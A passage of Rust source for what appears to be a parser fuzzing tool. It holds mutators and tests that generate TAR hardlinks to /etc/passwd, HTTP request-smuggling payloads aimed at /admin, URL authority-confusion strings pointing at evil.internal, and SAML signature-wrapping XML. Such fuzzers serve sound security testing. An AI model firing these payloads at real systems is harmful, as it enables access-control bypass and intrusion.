            out[157..157 + target.len()].copy_from_slice(target);
            out[124..136].copy_from_slice(b"00000000000\0");
            tar_recompute_checksum(&mut out[..512]);
            out.resize(out.len() + 1024, 0);
            Ok((out, "converted first TAR member into hardlink (typeflag='1') targeting `/etc/passwd`".into()))
        }
        "zero_eof_smuggle" => {
            let mut out = base;
            out.resize(out.len() + 1024, 0); // standard 2x512 zero EOF sentinel
            tar_append_entry(&mut out, "smuggled_after_eof.txt", b'0', b"__catdog_evil__\n", "");
            out.resize(out.len() + 1024, 0);
            Ok((out, "smuggled extra TAR member after 1024-byte zero EOF blocks".into()))
        }
        other => Err(format!("unknown tar op: {other}")),
    }
}

// =============================================================================
// HTTP/1.1 Request Smuggling & Header Canonicalization Mutators
// =============================================================================

fn normalize_http_seed(input: &[u8]) -> Result<String, String> {
    let s = std::str::from_utf8(input).map_err(|e| format!("invalid UTF-8 HTTP: {e}"))?;
    if s.contains("\r\n") {
        Ok(s.to_string())
    } else if s.contains('\n') {
        Ok(s.replace('\n', "\r\n"))
    } else {
        Ok(format!("POST / HTTP/1.1\r\nHost: allowed.example\r\nContent-Length: {}\r\n\r\n{s}", s.len()))
    }
}

fn mutate_http(op: &str, input: &[u8]) -> Result<(Vec<u8>, String), String> {
    let req = normalize_http_seed(input)?;
    let (head, body) = req
        .split_once("\r\n\r\n")
        .map(|(h, b)| (h.to_string(), b.to_string()))
        .unwrap_or((req.clone(), String::new()));

    match op {
        "cl_te_smuggle" => {
            let smuggled = "0\r\n\r\nGET /admin HTTP/1.1\r\nHost: internal.local\r\n\r\n";
            let out = format!(
                "{head}\r\nTransfer-Encoding: chunked\r\nContent-Length: 4\r\n\r\n{smuggled}"
            );
            Ok((out.into_bytes(), "injected conflicting Content-Length + Transfer-Encoding: chunked (CL.TE)".into()))
        }
        "te_obfuscated" => {
            let out = format!(
                "{head}\r\nTransfer-Encoding:\tchunked\r\nTransfer-Encoding: xchunked\r\n\r\n0\r\n\r\n"
            );
            Ok((out.into_bytes(), "injected obfuscated Transfer-Encoding header variants".into()))
        }
        "dup_content_length" => {
            let out = format!(
                "{head}\r\nContent-Length: 0\r\nContent-Length: {}\r\n\r\n{}",
                body.len().max(5),
                if body.is_empty() { "ADMIN" } else { &body }
            );
            Ok((out.into_bytes(), "injected conflicting duplicate Content-Length headers".into()))
        }
        "dup_host_header" => {
            let out = format!("{head}\r\nHost: evil.internal\r\n\r\n{body}");
            Ok((out.into_bytes(), "appended second conflicting `Host: evil.internal` header".into()))
        }
        "crlf_header_inject" => {
            let out = format!("{head}\r\nX-Forwarded-For: 127.0.0.1\r\nX-Original-URL: /admin\r\n\r\n{body}");
            Ok((out.into_bytes(), "injected spoofed hop/override headers (X-Forwarded-For, X-Original-URL)".into()))
        }
        "bare_lf_split" => {
            let out = req.replace("\r\n", "\n");
            Ok((out.into_bytes(), "downgraded CRLF delimiters to bare LF line endings".into()))
        }
        "absolute_form_mismatch" => {
            let mut lines: Vec<&str> = head.split("\r\n").collect();
            if let Some(first) = lines.first_mut() {
                let parts: Vec<&str> = first.split_whitespace().collect();
                let method = parts.first().copied().unwrap_or("GET");
                let ver = parts.get(2).copied().unwrap_or("HTTP/1.1");
                let rewritten = format!("{method} http://evil.internal/admin {ver}");
                let mut rest = String::new();
                rest.push_str(&rewritten);
                for l in &lines[1..] {
                    rest.push_str("\r\n");
                    rest.push_str(l);
                }
                rest.push_str("\r\n\r\n");
                rest.push_str(&body);
                return Ok((rest.into_bytes(), "rewrote request-target to absolute-form `http://evil.internal/admin` differing from Host".into()));
            }
            Err("empty HTTP request line".into())
        }
        "space_before_colon" => {
            let mut lines: Vec<String> = head.split("\r\n").map(String::from).collect();
            let mut modified = false;
            for line in lines.iter_mut().skip(1) {
                if let Some(pos) = line.find(':') {
                    line.insert(pos, ' ');
                    modified = true;
                    break;
                }
            }
            if !modified {
                lines.push("X-Catdog : 1".into());
            }
            let out = format!("{}\r\n\r\n{body}", lines.join("\r\n"));
            Ok((out.into_bytes(), "inserted obs-space before colon in header field-name (RFC 9112 §5.1)".into()))
        }
        other => Err(format!("unknown http op: {other}")),
    }
}

// =============================================================================
// URL (WHATWG vs RFC 3986) Authority & Path Confusion Mutators
// =============================================================================

fn mutate_url(op: &str, input: &[u8]) -> Result<(Vec<u8>, String), String> {
    let raw = std::str::from_utf8(input)
        .map_err(|e| format!("invalid UTF-8 URL: {e}"))?
        .trim();
    let (scheme, rest) = raw
        .split_once("://")
        .unwrap_or(("https", raw));
    let (authority, path_q) = match rest.find(['/', '?', '#']) {
        Some(idx) => (&rest[..idx], &rest[idx..]),
        None => (rest, "/"),
    };
    let host_clean = if authority.is_empty() { "allowed.example" } else { authority };

    match op {
        "backslash_authority" => {
            let out = format!("{scheme}://evil.internal\\@{host_clean}{path_q}");
            Ok((out.into_bytes(), "injected backslash-at authority confusion (`evil.internal\\@host`)".into()))
        }
        "userinfo_at_host" => {
            let out = format!("{scheme}://{host_clean}@evil.internal{path_q}");
            Ok((out.into_bytes(), "wrapped trusted host as userinfo before `@evil.internal`".into()))
        }
        "double_at_userinfo" => {
            let out = format!("{scheme}://user@{host_clean}@evil.internal{path_q}");
            Ok((out.into_bytes(), "injected double-`@` userinfo/host split (`user@host@evil.internal`)".into()))
        }
        "dot_segment_encoded" => {
            let out = format!("{scheme}://{host_clean}/public/%2e%2e/%2e%2e/admin");
            Ok((out.into_bytes(), "injected percent-encoded dot-segments `/%2e%2e/%2e%2e/admin`".into()))
        }
        "ipv6_mapped_loopback" => {
            let out = format!("{scheme}://[::ffff:127.0.0.1]{path_q}");
            Ok((out.into_bytes(), "rewrote host to IPv6-mapped IPv4 loopback `[::ffff:127.0.0.1]`".into()))
        }
        "scheme_whitespace" => {
            let out = format!(" \t{scheme}://{host_clean}\t{path_q}");
            Ok((out.into_bytes(), "injected leading/internal ASCII tab whitespace (WHATWG strips tabs)".into()))
        }
        "port_confusion" => {
            let out = format!("{scheme}://{host_clean}:80@evil.internal:443{path_q}");
            Ok((out.into_bytes(), "injected ambiguous `:port@host:port` authority confusion".into()))
        }
        "fragment_before_query" => {
            let out = format!("{scheme}://evil.internal#@/{host_clean}{path_q}");
            Ok((out.into_bytes(), "inserted fragment `#@` before trusted host suffix".into()))
        }
        other => Err(format!("unknown url op: {other}")),
    }
}

// =============================================================================
// XML / SAML / XMLDSig Structural Mutators
// =============================================================================

fn mutate_xml(op: &str, input: &[u8]) -> Result<(Vec<u8>, String), String> {
    let s = std::str::from_utf8(input)
        .map_err(|e| format!("invalid UTF-8 XML: {e}"))?
        .trim();
    if s.is_empty() || !s.contains('<') {
        return Err("input is not XML".into());
    }
    match op {
        "comment_split_text" => {
            // Find first `>text<` and split text with `<!--catdog-->`
            if let Some(gt) = s.find('>') {
                if let Some(rel_lt) = s[gt + 1..].find('<') {
                    let text_start = gt + 1;
                    let text_end = text_start + rel_lt;
                    let inner = &s[text_start..text_end];
                    if !inner.trim().is_empty() {
                        let mid = text_start + (inner.len() / 2).max(1);
                        let mut out = String::with_capacity(s.len() + 16);
                        out.push_str(&s[..mid]);
                        out.push_str("<!--catdog-->");
                        out.push_str(&s[mid..]);
                        return Ok((out.into_bytes(), "split XML text node with `<!--catdog-->` comment (SAML NameID split)".into()));
                    }
                }
            }
            let out = format!("{s}<!--catdog-->");
            Ok((out.into_bytes(), "appended XML comment node".into()))
        }
        "dup_id_attr" => {
            // Duplicate first opening element with a colliding ID="catdog-xsw-1"
            let wrapped = format!("<Wrapper><Shadow ID=\"catdog-xsw-1\">admin@victim.test</Shadow>{s}</Wrapper>");
            Ok((wrapped.into_bytes(), "wrapped XML with colliding duplicate ID element for XSW testing".into()))
        }
        "cdata_wrap_text" => {
            if let Some(gt) = s.find('>') {
                if let Some(rel_lt) = s[gt + 1..].find('<') {
                    let text_start = gt + 1;
                    let text_end = text_start + rel_lt;
                    let inner = &s[text_start..text_end];
                    if !inner.trim().is_empty() {
                        let out = format!("{}<![CDATA[{}]]>{}", &s[..text_start], inner, &s[text_end..]);
                        return Ok((out.into_bytes(), "wrapped XML text content in `<![CDATA[...]]>` section".into()));
                    }
                }
            }
            let out = format!("<Root><![CDATA[{s}]]></Root>");
            Ok((out.into_bytes(), "wrapped XML payload in CDATA section".into()))
        }
        "namespace_redeclare" => {
            if let Some(gt) = s.find('>') {
                let is_self_closing = gt > 0 && s.as_bytes()[gt - 1] == b'/';
                let insert_at = if is_self_closing { gt - 1 } else { gt };
                let out = format!(
                    "{} xmlns:evil=\"urn:catdog:shadow\"{}",
                    &s[..insert_at],
                    &s[insert_at..]
                );
                return Ok((out.into_bytes(), "injected colliding XML namespace declaration on root element".into()));
            }
            Err("malformed XML tag".into())
        }
        "doctype_entity" => {
            let out = format!(
                "<!DOCTYPE root [ <!ENTITY catdog \"__catdog_entity__\"> ]>\n{s}"
            );
            Ok((out.into_bytes(), "prepended internal DTD subset with custom ENTITY declaration".into()))
        }
        "pi_inject" => {
            if let Some(gt) = s.find('>') {
                let out = format!("{}<?catdog pi?>{}", &s[..=gt], &s[gt + 1..]);
                return Ok((out.into_bytes(), "injected XML processing instruction `<?catdog pi?>` inside root element".into()));
            }
            Err("malformed XML tag".into())
        }
        other => Err(format!("unknown xml op: {other}")),
    }
}

// =============================================================================
// Deterministic SplitMix64 PRNG + Fuzz Batch Generator (`fuzz-batch` CLI)
// =============================================================================

struct SplitMix64(u64);

impl SplitMix64 {
    fn new(seed: u64) -> Self {
        Self(seed ^ 0x9e37_79b9_7f4a_7c15)
    }
    fn next_u64(&mut self) -> u64 {
        self.0 = self.0.wrapping_add(0x9e37_79b9_7f4a_7c15);
        let mut z = self.0;
        z = (z ^ (z >> 30)).wrapping_mul(0xbf58_476d_1ce4_e5b9);
        z = (z ^ (z >> 27)).wrapping_mul(0x94d0_49bb_1331_11eb);
        z ^ (z >> 31)
    }
    fn next_usize(&mut self, bound: usize) -> usize {
        if bound == 0 {
            return 0;
        }
        (self.next_u64() as usize) % bound
    }
}

pub fn fuzz_batch(
    format: &str,
    seed_input: &[u8],
    count: usize,
    seed: u64,
) -> Result<Vec<FuzzBatchEntry>, String> {
    let ops = ops_for_format(format).ok_or_else(|| format!("unsupported format: {format}"))?;
    let mut rng = SplitMix64::new(seed);
    let mut out = Vec::with_capacity(count);

    // Phase 1: sweep all grammar ops once first (deterministic coverage), then stack/havoc chains
    for idx in 0..count {
        if idx < ops.len() {
            let op = ops[idx];
            if let Ok((mutated, note)) = apply_mutation(format, op, seed_input) {
                out.push(FuzzBatchEntry {
                    op: op.to_string(),
                    hex: hex::encode(mutated),
                    note,
                });
                continue;
            }
        }
        // Stacked 1..3 grammar mutation chain + optional byte-level tweak
        let steps = 1 + rng.next_usize(3);
        let mut cur = seed_input.to_vec();
        let mut applied_ops = Vec::new();
        let mut notes = Vec::new();
        for _ in 0..steps {
            let op = ops[rng.next_usize(ops.len())];
            if let Ok((next_buf, note)) = apply_mutation(format, op, &cur) {
                cur = next_buf;
                applied_ops.push(op.to_string());
                notes.push(note);
            }
        }
        if applied_ops.is_empty() || cur == seed_input {
            // Deterministic byte-level havoc fallback so every batch slot explores new inputs
            let byte_ops = catalog().bytes;
            let bop = byte_ops[rng.next_usize(byte_ops.len())];
            if let Ok((next_buf, note)) = apply_mutation("bytes", bop, &cur) {
                cur = next_buf;
                applied_ops.push(format!("bytes:{bop}"));
                notes.push(note);
            } else {
                cur.push((rng.next_u64() & 0xff) as u8);
                applied_ops.push("bytes:append_rand".into());
                notes.push("appended deterministic PRNG byte".into());
            }
        }
        out.push(FuzzBatchEntry {
            op: applied_ops.join("+"),
            hex: hex::encode(cur),
            note: notes.join("; "),
        });
    }
    Ok(out)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_yaml_mutations() {
        let sample = b"spec:\n  hostNetwork: true\n  runAsUser: 0\n";
        for op in catalog().yaml {
            let (mutated, note) = apply_mutation("yaml", op, sample).expect(op);
            assert_ne!(mutated, sample, "op {op} did not modify YAML");
            assert!(!note.is_empty());
        }
    }

    #[test]
    fn test_cbor_mutations() {
        // { "a": 1, "b": 2 } -> a2 61 61 01 61 62 02
        let sample = hex::decode("a2616101616202").unwrap();
        for op in catalog().cbor {
            let (mutated, note) = apply_mutation("cbor", op, &sample).expect(op);
            assert_ne!(mutated, sample, "op {op} did not modify payload");
            assert!(!note.is_empty());
        }
    }

    #[test]
    fn test_json_mutations() {
        let sample = br#"{"type":"webauthn.get","challenge":"abc","origin":"https://example.com"}"#;
        for op in catalog().json {
            let (mutated, note) = apply_mutation("json", op, sample).expect(op);
            assert_ne!(mutated, sample, "op {op} did not modify payload");
            assert!(!note.is_empty());
        }
    }

    #[test]
    fn test_der_mutations() {
        // SEQUENCE { SEQUENCE { OID 1.2.3 }, BIT STRING (unused=0, 0xaa 0xbb) }
        let sample = hex::decode("300b300406022a03030300aabb").unwrap();
        for op in catalog().der {
            let (mutated, note) = apply_mutation("der", op, &sample).expect(op);
            assert_ne!(mutated, sample, "op {op} did not modify payload");
            assert!(!note.is_empty());
        }
    }

    #[test]
    fn test_tar_http_url_xml_mutations_and_fuzz_batch() {
        // TAR
        let mut tar_seed = Vec::new();
        tar_append_entry(&mut tar_seed, "hello.txt", b'0', b"world\n", "");
        tar_seed.resize(tar_seed.len() + 1024, 0);
        for op in catalog().tar {
            let (mutated, note) = apply_mutation("tar", op, &tar_seed).expect(op);
            assert_ne!(mutated, tar_seed, "tar op {op} did not modify TAR");
            assert!(!note.is_empty());
            assert_eq!(mutated.len() % 512, 0);
        }

        // HTTP
        let http_seed = b"GET /public HTTP/1.1\r\nHost: allowed.example\r\n\r\n";
        for op in catalog().http {
            let (mutated, note) = apply_mutation("http", op, http_seed).expect(op);
            assert_ne!(mutated, http_seed, "http op {op} did not modify HTTP");
            assert!(!note.is_empty());
        }

        // URL
        let url_seed = b"https://allowed.example/api/v1/items";
        for op in catalog().url {
            let (mutated, note) = apply_mutation("url", op, url_seed).expect(op);
            assert_ne!(mutated, url_seed, "url op {op} did not modify URL");
            assert!(!note.is_empty());
        }

        // XML
        let xml_seed = b"<NameID>admin@example.com.evil.com</NameID>";
        for op in catalog().xml {
            let (mutated, note) = apply_mutation("xml", op, xml_seed).expect(op);
            assert_ne!(mutated, xml_seed, "xml op {op} did not modify XML");
            assert!(!note.is_empty());
        }

        // Deterministic fuzz_batch reproducibility
        let b1 = fuzz_batch("url", url_seed, 16, 42).unwrap();
        let b2 = fuzz_batch("url", url_seed, 16, 42).unwrap();
        assert_eq!(b1.len(), 16);
        assert_eq!(b1[0].hex, b2[0].hex);
        assert_eq!(b1[15].hex, b2[15].hex);
    }

    #[test]
    fn test_bytes_mutations() {
        let sample = vec![0x10, 0x20, 0x30];
        for op in catalog().bytes {
            let (mutated, _) = apply_mutation("bytes", op, &sample).expect(op);
            assert_ne!(mutated, sample);
        }
    }
}
